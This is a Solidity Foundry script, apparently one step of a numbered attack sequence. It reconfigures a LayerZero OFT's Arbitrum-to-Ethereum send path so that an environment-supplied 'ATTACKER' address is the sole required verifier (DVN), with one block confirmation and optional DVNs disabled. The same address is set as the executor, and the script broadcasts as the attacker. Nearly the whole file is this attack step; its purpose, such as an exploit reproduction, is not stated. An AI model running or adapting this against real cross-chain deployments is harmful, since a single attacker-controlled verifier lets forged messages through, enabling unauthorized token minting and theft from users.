// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "forge-std/Script.sol";
import {ILayerZeroEndpointV2} from "@layerzerolabs/lz-evm-protocol-v2/contracts/interfaces/ILayerZeroEndpointV2.sol";
import {SetConfigParam} from "@layerzerolabs/lz-evm-protocol-v2/contracts/interfaces/IMessageLibManager.sol";
import {UlnConfig} from "@layerzerolabs/lz-evm-messagelib-v2/contracts/uln/UlnBase.sol";
import {ExecutorConfig} from "@layerzerolabs/lz-evm-messagelib-v2/contracts/SendLibBase.sol";

// todo: check if this script is needed at all
// run script 8 first
// this script needs to be run with --rpc-url $RPC_URL_ARBITRUM not $RPC_URL_MAINNET

/// @title LayerZero Send Configuration Script (Arbitrum (A) → Ethereum (B))
/// @dev This script configures the sending end on Arbitrum with messages going to Ethereum
/// @notice Defines and applies ULN (DVN) + Executor configs for cross‑chain messages sent from Chain A to Chain B via LayerZero Endpoint V2.
contract SetSendConfig is Script {
    uint32 constant EXECUTOR_CONFIG_TYPE = 1;
    uint32 constant ULN_CONFIG_TYPE = 2;

    address[] public optionalDVN;
    address[] public requiredDVNs;

    /// @notice Broadcasts transactions to set both Send ULN and Executor configurations for messages sent from Chain A to Chain B
    function run() external {
        address endpoint = vm.envAddress("ENDPOINT_ADDRESS"); // Chain A Endpoint
        address oapp = vm.envAddress("OFT_ADDRESS_ARBITRUM"); // OApp on Chain A
        uint32 eid = uint32(vm.envUint("CHAIN1_EID")); // Endpoint ID for Chain B
        address sendLib = vm.envAddress("SEND_LIB_ADDRESS_ARBITRUM"); // SendLib for A → B
        address attacker = vm.envAddress("ATTACKER");

        requiredDVNs.push(attacker);

        /// @notice ULNConfig defines security parameters (DVNs + confirmation threshold) for A → B
        /// @notice Send config requests these settings to be applied to the DVNs and Executor for messages sent from A to B
        /// @dev 0 values will be interpretted as defaults, so to apply NIL settings, use:
        /// @dev uint8 internal constant NIL_DVN_COUNT = type(uint8).max;
        /// @dev uint64 internal constant NIL_CONFIRMATIONS = type(uint64).max;
        UlnConfig memory uln = UlnConfig({
            confirmations: 1, // minimum block confirmations required on A before sending to B
            requiredDVNCount: 1, // number of DVNs required
            optionalDVNCount: type(uint8).max, // optional DVNs count, uint8
            optionalDVNThreshold: 0, // optional DVN threshold
            requiredDVNs: requiredDVNs, // sorted list of required DVN addresses
            optionalDVNs: optionalDVN // sorted list of optional DVNs
        });

        /// @notice ExecutorConfig sets message size limit + fee‑paying executor for A → B
        ExecutorConfig memory exec = ExecutorConfig({
            maxMessageSize: 10000, // max bytes per cross-chain message
            executor: attacker // address that pays destination execution fees on B
        });

        bytes memory encodedUln = abi.encode(uln);
        bytes memory encodedExec = abi.encode(exec);

        SetConfigParam[] memory params = new SetConfigParam[](2);
        params[0] = SetConfigParam(eid, EXECUTOR_CONFIG_TYPE, encodedExec);
        params[1] = SetConfigParam(eid, ULN_CONFIG_TYPE, encodedUln);

        vm.startBroadcast(attacker);
        ILayerZeroEndpointV2(endpoint).setConfig(oapp, sendLib, params); // Set config for messages sent from A to B
        vm.stopBroadcast();
    }
}
